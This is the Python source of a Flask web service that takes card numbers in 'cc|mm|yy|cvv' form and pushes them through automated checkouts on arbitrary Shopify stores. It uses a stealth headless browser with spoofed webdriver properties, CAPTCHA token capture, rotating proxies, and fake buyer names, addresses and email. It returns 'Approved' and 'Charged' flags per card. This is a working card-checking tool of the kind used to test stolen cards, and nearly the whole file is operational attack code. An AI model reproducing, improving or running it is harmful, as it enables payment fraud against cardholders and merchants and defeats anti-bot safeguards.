"""
Shopify Checkout API v2 — Render-ready (FIXED: PARSE_FAILED v2)

Playwright now extracts ALL checkout fields from the JS runtime + DOM:
  stableId, queueToken, sessionToken, sourceToken, webBuild,
  currencyCode, countryCode, tax, gateway, sitekey, captchaToken

Usage:
  GET  /?<card>&site=<site>[&proxy=<host:port:user:pass>]
  POST /checkout  JSON {"url","card","proxy"}
"""
import asyncio
import html
import os
import random
import re
import string
import time
import urllib.parse
from urllib.parse import urlparse

from flask import Flask, request, jsonify
from curl_cffi.requests import AsyncSession

try:
    from playwright.async_api import async_playwright
    HAS_PW = True
except Exception:
    HAS_PW = False

app = Flask(__name__)

C2C = {
    "USD": "US", "CAD": "CA", "INR": "IN", "AED": "AE",
    "HKD": "HK", "GBP": "GB", "CHF": "CH",
}

BOOK = {
    "US": {"address1": "123 Main", "city": "NY", "postalCode": "10080", "zoneCode": "NY", "countryCode": "US", "phone": "2194157586"},
    "CA": {"address1": "88 Queen", "city": "Toronto", "postalCode": "M5J2J3", "zoneCode": "ON", "countryCode": "CA", "phone": "4165550198"},
    "GB": {"address1": "221B Baker Street", "city": "London", "postalCode": "NW1 6XE", "zoneCode": "LND", "countryCode": "GB", "phone": "2079460123"},
    "IN": {"address1": "221B MG", "city": "Mumbai", "postalCode": "400001", "zoneCode": "MH", "countryCode": "IN", "phone": "+91 9876543210"},
    "AE": {"address1": "Burj Tower", "city": "Dubai", "postalCode": "", "zoneCode": "DU", "countryCode": "AE", "phone": "+971 50 123 4567"},
    "HK": {"address1": "Nathan 88", "city": "Kowloon", "postalCode": "", "zoneCode": "KL", "countryCode": "HK", "phone": "+852 5555 5555"},
    "CN": {"address1": "8 Zhongguancun Street", "city": "Beijing", "postalCode": "100080", "zoneCode": "BJ", "countryCode": "CN", "phone": "1062512345"},
    "CH": {"address1": "Gotthardstrasse 17", "city": "Schweiz", "postalCode": "6430", "zoneCode": "SZ", "countryCode": "CH", "phone": "445512345"},
    "AU": {"address1": "1 Martin Place", "city": "Sydney", "postalCode": "2000", "zoneCode": "NSW", "countryCode": "AU", "phone": "291234567"},
    "DEFAULT": {"address1": "123 Main", "city": "New York", "postalCode": "10080", "zoneCode": "NY", "countryCode": "US", "phone": "2194157586"},
}


def pick_addr(url, cc=None, rc=None):
    cc = (cc or "").upper()
    rc = (rc or "").upper()
    tcn = urlparse(url).netloc.split(".")[-1].upper()
    if tcn in BOOK:
        return BOOK[tcn]
    ccn = C2C.get(cc)
    if rc in BOOK and ccn == rc:
        return BOOK[rc]
    if rc in BOOK:
        return BOOK[rc]
    return BOOK["DEFAULT"]


def _json(resp):
    try:
        d = resp.json()
        return d if isinstance(d, dict) else {}
    except Exception:
        return {}


def get_product_id(response):
    data = _json(response)
    products_data = data.get("products") or []
    available = {}
    fallback = {}
    for product in products_data:
        for variant in product.get("variants") or product.get("productVariants") or []:
            pid = variant.get("id") or variant.get("variantId")
            raw_price = variant.get("price") or variant.get("amount")
            try:
                price = float(raw_price)
            except (TypeError, ValueError):
                continue
            if price < 0.1 or pid is None:
                continue
            if variant.get("available") is None or variant.get("available"):
                available[pid] = price
            else:
                fallback[pid] = price
    if available:
        pid = min(available, key=available.get)
        return pid, available[pid]
    if fallback:
        pid = min(fallback, key=fallback.get)
        return pid, fallback[pid]
    return None


def new_attempt_token():
    return "".join(random.choices(string.ascii_letters + string.digits, k=32))


def parse_proxy(raw):
    if not raw:
        return None
    raw = urllib.parse.unquote(raw).strip()
    scheme = "http"
    rest = raw
    if "://" in raw:
        scheme, rest = raw.split("://", 1)
    if "@" in rest:
        return f"{scheme}://{rest}"
    parts = rest.split(":")
    if len(parts) == 4:
        host, port, user, pw = parts
        return f"{scheme}://{user}:{pw}@{host}:{port}"
    if len(parts) == 2:
        host, port = parts
        return f"{scheme}://{host}:{port}"
    return raw if "://" in raw else f"http://{raw}"


async def extract_checkout_data_playwright(checkout_url, proxy=None, timeout=60):
    """
    Loads checkout in stealth Chromium and extracts ALL required fields.
    Returns dict with keys: stableId, queueToken, sessionToken, sourceToken,
    webBuild, currencyCode, countryCode, tax, gateway, sitekey, captchaToken,
    shopToken (storefront access token if found).
    """
    result = {
        "stableId": None,
        "queueToken": None,
        "sessionToken": None,
        "sourceToken": None,
        "webBuild": None,
        "currencyCode": None,
        "countryCode": None,
        "tax": None,
        "gateway": None,
        "sitekey": None,
        "captchaToken": None,
        "shopToken": None,
    }
    if not HAS_PW:
        return result

    args = [
        "--disable-blink-features=AutomationControlled",
        "--no-sandbox",
        "--disable-dev-shm-usage",
        "--disable-gpu",
        "--window-size=390,844",
    ]
    proxy_cfg = {"server": proxy} if proxy else None

    try:
        async with async_playwright() as p:
            browser = await p.chromium.launch(headless=True, args=args, proxy=proxy_cfg)
            ctx = await browser.new_context(
                viewport={"width": 390, "height": 844},
                user_agent=(
                    "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 "
                    "(KHTML, like Gecko) Chrome/137.0.0.0 Mobile Safari/537.36"
                ),
                locale="en-US",
                timezone_id="America/New_York",
                is_mobile=True,
                has_touch=True,
            )
            await ctx.add_init_script(
                """
                Object.defineProperty(navigator, 'webdriver', {get: () => undefined});
                Object.defineProperty(navigator, 'plugins', {get: () => [1,2,3,4,5]});
                Object.defineProperty(navigator, 'languages', {get: () => ['en-US','en']});
                window.chrome = { runtime: {} };
                """
            )
            page = await ctx.new_page()
            await page.goto(checkout_url, wait_until="networkidle",
                            timeout=timeout * 1000)

            # Give the page a moment to hydrate tokens
            await asyncio.sleep(2)

            # ----- Extract everything via JS context -----
            try:
                data = await page.evaluate("""
                    () => {
                        const out = {};

                        // ---- Helper: unescape HTML entities ----
                        function unescape(s) {
                            if (!s) return s;
                            return s.replace(/&quot;/g, '"')
                                    .replace(/&#34;/g, '"')
                                    .replace(/&amp;/g, '&')
                                    .replace(/&lt;/g, '<')
                                    .replace(/&gt;/g, '>');
                        }

                        // ---- 1. Meta tags (order-agnostic) ----
                        const metas = document.querySelectorAll('meta');
                        for (const m of metas) {
                            const name = (m.getAttribute('name') || '').toLowerCase();
                            const content = m.getAttribute('content') || '';
                            if (name.includes('session') && name.includes('token')) {
                                out.sessionToken = unescape(content);
                            }
                            if (name.includes('source') && name.includes('token')) {
                                out.sourceToken = unescape(content);
                            }
                            if (name.includes('client-bundle-info')) {
                                out.webBuild = unescape(content);
                            }
                        }

                        // ---- 2. Shopify globals ----
                        if (window.Shopify) {
                            if (window.Shopify.sessionToken) out.sessionToken = window.Shopify.sessionToken;
                            if (window.Shopify.sourceToken) out.sourceToken = window.Shopify.sourceToken;
                            if (window.Shopify.checkout) {
                                if (window.Shopify.checkout.sessionToken) out.sessionToken = window.Shopify.checkout.sessionToken;
                                if (window.Shopify.checkout.sourceToken) out.sourceToken = window.Shopify.checkout.sourceToken;
                            }
                            if (window.Shopify.shop) out.shopToken = window.Shopify.shop;
                        }

                        // ---- 3. Common globals ----
                        if (window.__SHOPIFY_SESSION_TOKEN__) out.sessionToken = window.__SHOPIFY_SESSION_TOKEN__;
                        if (window.__SHOPIFY_SOURCE_TOKEN__) out.sourceToken = window.__SHOPIFY_SOURCE_TOKEN__;
                        if (window.sessionToken) out.sessionToken = window.sessionToken;
                        if (window.sourceToken) out.sourceToken = window.sourceToken;

                        // ---- 4. Hidden inputs ----
                        const si = document.querySelector('input[name="sessionToken"], textarea[name="sessionToken"]');
                        if (si && si.value) out.sessionToken = si.value;
                        const so = document.querySelector('input[name="sourceToken"], textarea[name="sourceToken"]');
                        if (so && so.value) out.sourceToken = so.value;

                        // ---- 5. stableId + queueToken from window / meta ----
                        if (window.__STABLE_ID__) out.stableId = window.__STABLE_ID__;
                        if (window.__QUEUE_TOKEN__) out.queueToken = window.__QUEUE_TOKEN__;
                        // try meta names
                        for (const m of metas) {
                            const name = (m.getAttribute('name') || '').toLowerCase();
                            const content = m.getAttribute('content') || '';
                            if (name.includes('stable') && !out.stableId) out.stableId = content;
                            if (name.includes('queue') && name.includes('token') && !out.queueToken) out.queueToken = content;
                        }

                        // ---- 6. currency + country from page text or globals ----
                        if (window.__CURRENCY__) out.currencyCode = window.__CURRENCY__;
                        if (window.__COUNTRY__) out.countryCode = window.__COUNTRY__;
                        // look for currency in JSON-LD or data attributes
                        const html = document.documentElement.innerHTML;
                        const curMatch = html.match(/"currencyCode"\\s*:\\s*"([A-Z]{3})"/);
                        if (curMatch) out.currencyCode = curMatch[1];
                        const ctryMatch = html.match(/"countryCode"\\s*:\\s*"([A-Z]{2})"/);
                        if (ctryMatch) out.countryCode = ctryMatch[1];

                        // ---- 7. tax / gateway from inline JSON ----
                        const taxMatch = html.match(/"totalTaxAndDutyAmount"\\s*:\\s*\\{[^}]*"value"\\s*:\\s*\\{[^}]*"amount"\\s*:\\s*"([\\d.]+)"/);
                        if (taxMatch) out.tax = taxMatch[1];

                        const gateMatch = html.match(/"extensibilityDisplayName"\\s*:\\s*"([^"]+)"/);
                        if (gateMatch) out.gateway = gateMatch[1];

                        // ---- 8. sitekey ----
                        const siteEl = document.querySelector('[data-sitekey]');
                        if (siteEl) out.sitekey = siteEl.getAttribute('data-sitekey');
                        if (!out.sitekey) {
                            const sm = html.match(/data-sitekey="([^"]+)"/);
                            if (sm) out.sitekey = sm[1];
                        }

                        // ---- 9. captcha token ----
                        if (window.hcaptcha && typeof window.hcaptcha.getResponse === 'function') {
                            const r = window.hcaptcha.getResponse();
                            if (r) out.captchaToken = r;
                        }
                        if (!out.captchaToken) {
                            const capEl = document.querySelector('textarea[name="h-captcha-response"], input[name="h-captcha-response"]');
                            if (capEl && capEl.value) out.captchaToken = capEl.value;
                        }

                        return out;
                    }
                """)
                for k in result:
                    if data.get(k):
                        result[k] = data[k]
            except Exception:
                pass

            # ----- Captcha polling loop (if not yet obtained) -----
            if not result["captchaToken"]:
                deadline = time.time() + 30
                while time.time() < deadline and not result["captchaToken"]:
                    try:
                        val = await page.evaluate(
                            """
                            () => {
                              if (window.hcaptcha && typeof window.hcaptcha.getResponse === 'function') {
                                const r = window.hcaptcha.getResponse();
                                if (r) return r;
                              }
                              const el = document.querySelector(
                                'textarea[name="h-captcha-response"], input[name="h-captcha-response"]'
                              );
                              return el ? el.value : '';
                            }
                            """
                        )
                        if val and len(val) > 20:
                            result["captchaToken"] = val
                            break
                    except Exception:
                        pass
                    await asyncio.sleep(1.5)

            await browser.close()
    except Exception:
        pass

    return result


PROPOSAL_QUERY_TEMPLATE = """
query Proposal(
  $sessionInput: SessionTokenInput!,
  __CAPTCHA_DEF__
  $queueToken: String,
  $discounts: DiscountTermsInput,
  $delivery: DeliveryTermsInput,
  $merchandise: MerchandiseTermInput,
  $payment: PaymentTermInput,
  $buyerIdentity: BuyerIdentityTermInput,
  $taxes: TaxTermInput,
  $attemptToken: String
) {
  session(sessionInput: $sessionInput) {
    negotiate(
      input: {
        purchaseProposal: {
          __CAPTCHA_PASS__
          discounts: $discounts,
          delivery: $delivery,
          merchandise: $merchandise,
          payment: $payment,
          buyerIdentity: $buyerIdentity,
          taxes: $taxes
        }
      },
      queueToken: $queueToken,
      attemptToken: $attemptToken
    ) {
      result {
        ... on NegotiationResultAvailable {
          buyerProposal { sessionToken }
          sellerProposal {
            delivery {
              deliveryLines {
                availableDeliveryStrategies {
                  handle
                  deliveryStrategyBreakdown {
                    amount { value { amount currencyCode } }
                  }
                }
              }
            }
          }
        }
        ... on SubmittedForCompletion { receipt { id } }
        ... on NegotiationResultFailed { reportable }
      }
      errors { code localizedMessage }
    }
  }
}
"""

SUBMIT_QUERY_TEMPLATE = """
mutation SubmitForCompletion(
  $input: NegotiationInput!,
  $attemptToken: String!,
  __CAPTCHA_DEF__
) {
  submitForCompletion(
    input: $input,
    attemptToken: $attemptToken,
    __CAPTCHA_PASS__
  ) {
    ... on SubmitSuccess {
      receipt {
        __typename
        id
        token
        ... on FailedReceipt {
          processingError {
            ... on PaymentFailed { code messageUntranslated }
            ... on OrderCreationFailure { paymentsHaveBeenReverted }
          }
        }
      }
    }
    ... on SubmitAlreadyAccepted {
      receipt {
        __typename
        id
        token
        ... on FailedReceipt {
          processingError {
            ... on PaymentFailed { code messageUntranslated }
          }
        }
      }
    }
    ... on SubmittedForCompletion {
      receipt {
        __typename
        id
        token
        ... on FailedReceipt {
          processingError {
            ... on PaymentFailed { code messageUntranslated }
          }
        }
      }
    }
    ... on SubmitFailed { reason }
    ... on SubmitRejected { errors { code localizedMessage } }
    ... on Throttled { pollAfter queueToken }
    ... on CheckpointDenied { redirectUrl }
  }
}
"""


def build_proposal_query(include_captcha):
    q = PROPOSAL_QUERY_TEMPLATE
    q = q.replace("__CAPTCHA_DEF__", "$captcha: CaptchaInput," if include_captcha else "")
    q = q.replace("__CAPTCHA_PASS__", "captcha: $captcha," if include_captcha else "")
    return q


def build_submit_query(include_captcha):
    q = SUBMIT_QUERY_TEMPLATE
    q = q.replace("__CAPTCHA_DEF__", "$captcha: CaptchaInput" if include_captcha else "")
    q = q.replace("__CAPTCHA_PASS__", "captcha: $captcha," if include_captcha else "")
    q = q.replace(",\n  )", "\n  )")
    return q


async def shopify_checkout(url, card, proxy=None):
    start = time.time()
    card_str = card
    gate = "Unknown"
    price_display = "N/A"

    def finish(approved, charged, response_code):
        return {
            "CC": card_str,
            "Approved": "True" if approved else "False",
            "Charged": "True" if charged else "False",
            "Gate": gate,
            "Price": price_display,
            "Response": response_code,
            "Time": f"{round(time.time() - start, 1)}s",
        }

    try:
        url = (url or "").strip().rstrip("/")
        if "://" not in url:
            url = f"https://{url}"
        domain = urlparse(url).netloc
        if not domain:
            return finish(False, False, "BAD_URL")

        parts = [p.strip() for p in card.split("|")]
        if len(parts) != 4:
            return finish(False, False, "BAD_CARD_FORMAT")
        cc, mes, ano, cvv = parts

        async with AsyncSession(impersonate="chrome124", proxy=proxy) as session:
            # 1. product discovery
            r = await session.get(
                f"{url}/products.json",
                headers={"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
                         "AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Safari/537.36"},
            )
            found = get_product_id(r)
            if not found:
                return finish(False, False, "NO_PRODUCT")
            product_id, price = found

            # 2. storefront token
            try:
                r = await session.get(url)
            except Exception:
                return finish(False, False, "SITE_DEAD")

            # simple capture for accessToken
            m = re.search(r'"accessToken"\s*:\s*"([^"]+)"', r.text)
            store_token = m.group(1) if m else None
            if not store_token:
                return finish(False, False, "NO_SITE_KEY")

            # 3. cart
            headers = {
                "accept": "application/json",
                "accept-language": "en-US,en;q=0.9",
                "content-type": "application/json",
                "origin": url,
                "user-agent": "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 "
                              "(KHTML, like Gecko) Chrome/137.0.0.0 Mobile Safari/537.36",
                "x-sdk-variant": "portable-wallets",
                "x-shopify-storefront-access-token": store_token,
                "x-start-wallet-checkout": "true",
                "x-wallet-name": "MoreOptions",
            }
            payload = {
                "query": (
                    "mutation cartCreate($input:CartInput!$country:CountryCode$language:LanguageCode)"
                    "@inContext(country:$country language:$language){"
                    "result: cartCreate(input:$input){"
                    "cart{id checkoutUrl}"
                    "userErrors{message}"
                    "}}"
                ),
                "variables": {
                    "input": {
                        "lines": [{"merchandiseId": f"gid://shopify/ProductVariant/{product_id}",
                                   "quantity": 1}],
                        "discountCodes": [],
                    },
                    "country": "US",
                    "language": "EN",
                },
            }
            r = await session.post(f"{url}/api/unstable/graphql.json",
                                   params={"operation_name": "cartCreate"},
                                   headers=headers, json=payload)
            data = _json(r)
            result_node = (data.get("data") or {}).get("result") or {}
            user_errors = result_node.get("userErrors") or []
            if user_errors:
                msg = user_errors[0].get("message", "UNKNOWN")
                return finish(False, False, f"CART_ERR: {msg[:60]}")
            cart = result_node.get("cart") or {}
            checkout_url = cart.get("checkoutUrl")
            if not checkout_url:
                return finish(False, False, "NO_CART")

            # 4. Playwright extraction — all fields
            pw = await extract_checkout_data_playwright(checkout_url, proxy=proxy)

            stable_id = pw.get("stableId")
            queue_token = pw.get("queueToken")
            session_token = pw.get("sessionToken")
            source_token = pw.get("sourceToken")
            web_build = pw.get("webBuild")
            currencyCode = pw.get("currencyCode") or "USD"
            countryCode = pw.get("countryCode") or "US"
            tax = pw.get("tax") or "0.00"
            raw_gate = pw.get("gateway")
            if raw_gate:
                gate = raw_gate
            sitekey = pw.get("sitekey")
            captcha_token = pw.get("captchaToken")

            try:
                price_display = f"{float(price):.2f} {currencyCode}"
            except (TypeError, ValueError):
                price_display = f"{price} {currencyCode}"

            # If tokens still missing, try a second Playwright pass with longer wait
            if not session_token or not source_token or not stable_id or not queue_token:
                pw2 = await extract_checkout_data_playwright(checkout_url, proxy=proxy, timeout=90)
                stable_id = stable_id or pw2.get("stableId")
                queue_token = queue_token or pw2.get("queueToken")
                session_token = session_token or pw2.get("sessionToken")
                source_token = source_token or pw2.get("sourceToken")
                web_build = web_build or pw2.get("webBuild")
                currencyCode = currencyCode or pw2.get("currencyCode") or "USD"
                countryCode = countryCode or pw2.get("countryCode") or "US"
                tax = tax or pw2.get("tax") or "0.00"
                raw_gate = raw_gate or pw2.get("gateway")
                if raw_gate:
                    gate = raw_gate
                sitekey = sitekey or pw2.get("sitekey")
                captcha_token = captcha_token or pw2.get("captchaToken")

            missing = [n for n, v in {
                "stableId": stable_id,
                "queueToken": queue_token,
                "sessionToken": session_token,
                "sourceToken": source_token,
                "webBuild": web_build,
            }.items() if not v]
            if missing:
                return finish(False, False, f"PARSE_FAILED: {','.join(missing)}")

            try:
                float(tax)
            except (TypeError, ValueError):
                tax = "0.00"

            addr = pick_addr(url, cc=currencyCode, rc=countryCode)

            # 5. PCI session
            pci_headers = {
                "authority": "checkout.pci.shopifyinc.com",
                "accept": "application/json",
                "content-type": "application/json",
                "origin": "https://checkout.pci.shopifyinc.com",
                "user-agent": "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 "
                              "(KHTML, like Gecko) Chrome/137.0.0.0 Mobile Safari/537.36",
            }
            pci_json = {
                "credit_card": {
                    "number": cc, "month": mes, "year": ano,
                    "verification_value": cvv, "start_month": None, "start_year": None,
                    "issue_number": "", "name": "Laka Lama",
                },
                "payment_session_scope": domain,
            }
            r = await session.post("https://checkout.pci.shopifyinc.com/sessions",
                                   headers=pci_headers, json=pci_json)
            pci = _json(r)
            if not pci.get("id"):
                return finish(False, False, "PCI_FAILED")

            await asyncio.sleep(0.1)

            base_headers = {
                "authority": domain,
                "accept": "application/json",
                "accept-language": "en-US",
                "content-type": "application/json",
                "origin": url,
                "referer": url,
                "sec-ch-ua": '"Chromium";v="137", "Not/A)Brand";v="24"',
                "sec-ch-ua-mobile": "?1",
                "sec-ch-ua-platform": '"Android"',
                "sec-fetch-dest": "empty",
                "sec-fetch-mode": "cors",
                "sec-fetch-site": "same-origin",
                "shopify-checkout-client": "checkout-web/1.0",
                "user-agent": "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 "
                              "(KHTML, like Gecko) Chrome/137.0.0.0 Mobile Safari/537.36",
                "x-checkout-one-session-token": session_token,
                "x-checkout-web-build-id": web_build,
                "x-checkout-web-deploy-stage": "production",
                "x-checkout-web-server-handling": "fast",
                "x-checkout-web-server-rendering": "yes",
                "x-checkout-web-source-id": source_token,
            }

            def proposal_vars(cap_token, use_tax):
                v = {
                    "sessionInput": {"sessionToken": session_token},
                    "queueToken": queue_token,
                    "discounts": {"lines": [], "acceptUnexpectedDiscounts": True},
                    "delivery": {
                        "deliveryLines": [{
                            "destination": {"partialStreetAddress": {
                                "address1": addr["address1"], "city": addr["city"],
                                "countryCode": addr["countryCode"], "postalCode": addr["postalCode"],
                                "firstName": "Laka", "lastName": "Lama",
                                "zoneCode": addr["zoneCode"], "phone": addr["phone"],
                                "oneTimeUse": False,
                            }},
                            "selectedDeliveryStrategy": {
                                "deliveryStrategyMatchingConditions": {
                                    "estimatedTimeInTransit": {"any": True},
                                    "shipments": {"any": True},
                                },
                                "options": {},
                            },
                            "targetMerchandiseLines": {"any": True},
                            "deliveryMethodTypes": ["SHIPPING"],
                            "expectedTotalPrice": {"any": True},
                            "destinationChanged": False,
                        }],
                        "noDeliveryRequired": [],
                        "useProgressiveRates": False,
                        "prefetchShippingRatesStrategy": None,
                        "supportsSplitShipping": True,
                    },
                    "deliveryExpectations": {"deliveryExpectationLines": []},
                    "merchandise": {
                        "merchandiseLines": [{
                            "stableId": stable_id,
                            "merchandise": {"productVariantReference": {
                                "id": f"gid://shopify/ProductVariantMerchandise/{product_id}",
                                "variantId": f"gid://shopify/ProductVariant/{product_id}",
                                "properties": [], "sellingPlanId": None, "sellingPlanDigest": None,
                            }},
                            "quantity": {"items": {"value": 1}},
                            "expectedTotalPrice": {"value": {"amount": f"{price}",
                                                             "currencyCode": currencyCode}},
                            "lineComponentsSource": None,
                            "lineComponents": [],
                        }],
                    },
                    "memberships": {"memberships": []},
                    "payment": {
                        "totalAmount": {"any": True},
                        "paymentLines": [],
                        "billingAddress": {"streetAddress": {
                            "address1": addr["address1"], "city": addr["city"],
                            "countryCode": addr["countryCode"], "postalCode": addr["postalCode"],
                            "firstName": "Laka", "lastName": "Lama",
                            "zoneCode": addr["zoneCode"], "phone": addr["phone"],
                        }},
                    },
                    "buyerIdentity": {
                        "customer": {"presentmentCurrency": currencyCode, "countryCode": countryCode},
                        "email": "genmahuha@gmail.com",
                        "emailChanged": False,
                        "phoneCountryCode": countryCode,
                        "marketingConsent": [],
                        "shopPayOptInPhone": {"countryCode": countryCode},
                        "rememberMe": False,
                    },
                    "tip": {"tipLines": []},
                    "taxes": {
                        "proposedAllocations": None,
                        "proposedTotalAmount": {"value": {"amount": f"{use_tax}",
                                                           "currencyCode": currencyCode}},
                        "proposedTotalIncludedAmount": None,
                        "proposedMixedStateTotalAmount": None,
                        "proposedExemptions": [],
                    },
                    "note": {"message": None, "customAttributes": []},
                    "localizationExtension": {"fields": []},
                    "nonNegotiableTerms": None,
                    "scriptFingerprint": {
                        "signature": None, "signatureUuid": None,
                        "lineItemScriptChanges": [], "paymentScriptChanges": [],
                        "shippingScriptChanges": [],
                    },
                    "optionalDuties": {"buyerRefusesDuties": False},
                    "cartMetafields": [],
                }
                if cap_token:
                    v["captcha"] = {"provider": "HCAPTCHA", "token": cap_token}
                return v

            prop_payload = {
                "query": build_proposal_query(bool(captcha_token)),
                "variables": proposal_vars(captcha_token, tax),
                "operationName": "Proposal",
            }
            r = await session.post(f"{url}/checkouts/unstable/graphql",
                                   params={"operationName": "Proposal"},
                                   headers=base_headers, json=prop_payload)

            if "CAPTCHA" in r.text.upper() and not captcha_token:
                pw2 = await extract_checkout_data_playwright(checkout_url, proxy=proxy)
                captcha_token = pw2.get("captchaToken")
                if captcha_token:
                    prop_payload["query"] = build_proposal_query(True)
                    prop_payload["variables"] = proposal_vars(captcha_token, tax)
                    r = await session.post(f"{url}/checkouts/unstable/graphql",
                                           params={"operationName": "Proposal"},
                                           headers=base_headers, json=prop_payload)

            m = re.search(
                r'"totalTaxAndDutyAmount"\s*:\s*{[^}]*"value"\s*:\s*{[^}]*"amount"\s*:\s*"([\d.]+)"',
                r.text)
            if not m:
                m = re.search(
                    r'"totalAmountIncludedInTarget"\s*:\s*{[^}]*"value"\s*:\s*{[^}]*"amount"\s*:\s*"([\d.]+)"',
                    r.text)
            ttax = float(m.group(1)) if m else 0.0

            prop_payload["variables"] = proposal_vars(captcha_token, ttax)
            r = await session.post(f"{url}/checkouts/unstable/graphql",
                                   params={"operationName": "Proposal"},
                                   headers=base_headers, json=prop_payload)

            seller_data = _json(r)
            try:
                seller = (
                    seller_data["data"]["session"]["negotiate"]["result"]
                    ["sellerProposal"]["delivery"]["deliveryLines"][0]
                    ["availableDeliveryStrategies"][0]
                )
                amount = seller["deliveryStrategyBreakdown"][0]["amount"]["value"]["amount"]
                handle = seller.get("handle")
            except (KeyError, IndexError, TypeError):
                err_code = "NEGOTIATE_FAILED"
                try:
                    errs = seller_data["data"]["session"]["negotiate"]["errors"]
                    if errs:
                        err_code = (errs[0].get("code")
                                    or errs[0].get("localizedMessage")
                                    or err_code)
                except Exception:
                    pass
                if err_code == "NEGOTIATE_FAILED":
                    top_errs = seller_data.get("errors") or []
                    if top_errs:
                        err_code = top_errs[0].get("message", err_code)[:60]
                return finish(False, False, err_code)

            if not handle:
                return finish(False, False, "NO_HANDLE")

            try:
                total = price + float(amount) + float(ttax)
                price_display = f"{round(total, 2)} {currencyCode}"
            except (TypeError, ValueError):
                pass

            await asyncio.sleep(0.1)

            # 7. submit
            attempt_token = new_attempt_token()
            sub_vars = {
                "input": {
                    "sessionInput": {"sessionToken": session_token},
                    "queueToken": queue_token,
                },
                "attemptToken": attempt_token,
            }
            if captcha_token:
                sub_vars["captcha"] = {"provider": "HCAPTCHA", "token": captcha_token}

            sub_payload = {
                "query": build_submit_query(bool(captcha_token)),
                "variables": sub_vars,
                "operationName": "SubmitForCompletion",
            }
            r = await session.post(f"{url}/checkouts/unstable/graphql",
                                   params={"operationName": "SubmitForCompletion"},
                                   headers=base_headers, json=sub_payload)

            if "CAPTCHA" in r.text.upper() and not captcha_token:
                pw2 = await extract_checkout_data_playwright(checkout_url, proxy=proxy)
                captcha_token = pw2.get("captchaToken")
                if captcha_token:
                    sub_payload["query"] = build_submit_query(True)
                    sub_vars["captcha"] = {"provider": "HCAPTCHA", "token": captcha_token}
                    r = await session.post(f"{url}/checkouts/unstable/graphql",
                                           params={"operationName": "SubmitForCompletion"},
                                           headers=base_headers, json=sub_payload)

            result = _json(r)
            sub = (result.get("data") or {}).get("submitForCompletion") or {}

            approved = False
            charged = False
            response_code = "UNKNOWN"

            receipt = sub.get("receipt") if isinstance(sub, dict) else None
            if receipt:
                rtype = receipt.get("__typename") or ""
                if rtype == "FailedReceipt":
                    pe = receipt.get("processingError") or {}
                    code = pe.get("code") or pe.get("messageUntranslated") or "CARD_DECLINED"
                    response_code = code
                    approved = True
                    charged = False
                elif rtype == "ActionRequiredReceipt":
                    response_code = "ACTION_REQUIRED"
                    approved = True
                    charged = False
                else:
                    response_code = "ORDER_PAID"
                    approved = True
                    charged = True
            elif sub.get("errors"):
                errs = sub["errors"]
                err_code = errs[0].get("code") or errs[0].get("localizedMessage") or "SUBMIT_REJECTED"
                response_code = err_code
            elif sub.get("reason"):
                response_code = str(sub.get("reason"))
            elif sub.get("redirectUrl"):
                response_code = "CHECKPOINT_DENIED"
            elif sub.get("pollAfter"):
                response_code = "THROTTLED"
            else:
                if "CAPTCHA" in r.text.upper():
                    response_code = "CAPTCHA_REJECTED"
                elif "PAYMENT_FAILED" in r.text.upper() or "CARD_DECLINED" in r.text.upper():
                    response_code = "CARD_DECLINED"
                    approved = True
                else:
                    response_code = "SUBMIT_EMPTY"

            return finish(approved, charged, response_code)

    except Exception as e:
        return finish(False, False, f"ERROR: {str(e)[:80]}")


def _error_resp(card, code):
    return {
        "CC": card or "",
        "Approved": "False",
        "Charged": "False",
        "Gate": "Unknown",
        "Price": "N/A",
        "Response": code,
        "Time": "0.0s",
    }


@app.route("/", methods=["GET"])
def index():
    qs = request.query_string.decode(errors="ignore").strip()

    if not qs:
        return jsonify({
            "service": "shopify-checkout-v2",
            "status": "ok",
            "captcha": "playwright-local",
            "tls": "curl_cffi",
            "playwright_available": HAS_PW,
            "port": os.environ.get("PORT", "5000"),
            "usage": "GET /?<card>&site=<site>[&proxy=<host:port:user:pass>]",
        })

    segments = qs.split("&")
    card = urllib.parse.unquote(segments[0]).strip()

    args = {}
    for seg in segments[1:]:
        if "=" in seg:
            k, v = seg.split("=", 1)
            args[k.strip()] = urllib.parse.unquote(v.strip())

    site = args.get("site") or args.get("url") or args.get("domain")
    proxy = parse_proxy(args.get("proxy")) or os.environ.get("DEFAULT_PROXY")

    if not site or card.count("|") != 3:
        return jsonify(_error_resp(card, "MISSING_PARAMS")), 400

    try:
        result = asyncio.run(shopify_checkout(site, card, proxy=proxy))
    except Exception as e:
        result = _error_resp(card, f"SERVER_ERROR: {str(e)[:60]}")

    return jsonify(result)


@app.route("/checkout", methods=["POST"])
def checkout_post():
    body = request.get_json(silent=True) or {}
    url = body.get("url") or body.get("site") or body.get("domain")
    card = body.get("card") or body.get("cc")
    proxy = parse_proxy(body.get("proxy")) or os.environ.get("DEFAULT_PROXY")

    if not url or not card or card.count("|") != 3:
        return jsonify(_error_resp(card or "", "MISSING_PARAMS")), 400

    try:
        result = asyncio.run(shopify_checkout(url, card, proxy=proxy))
    except Exception as e:
        result = _error_resp(card, f"SERVER_ERROR: {str(e)[:60]}")

    return jsonify(result)


if __name__ == "__main__":
    port = int(os.environ.get("PORT", "5000"))
    app.run(host="0.0.0.0", port=port, threaded=True)
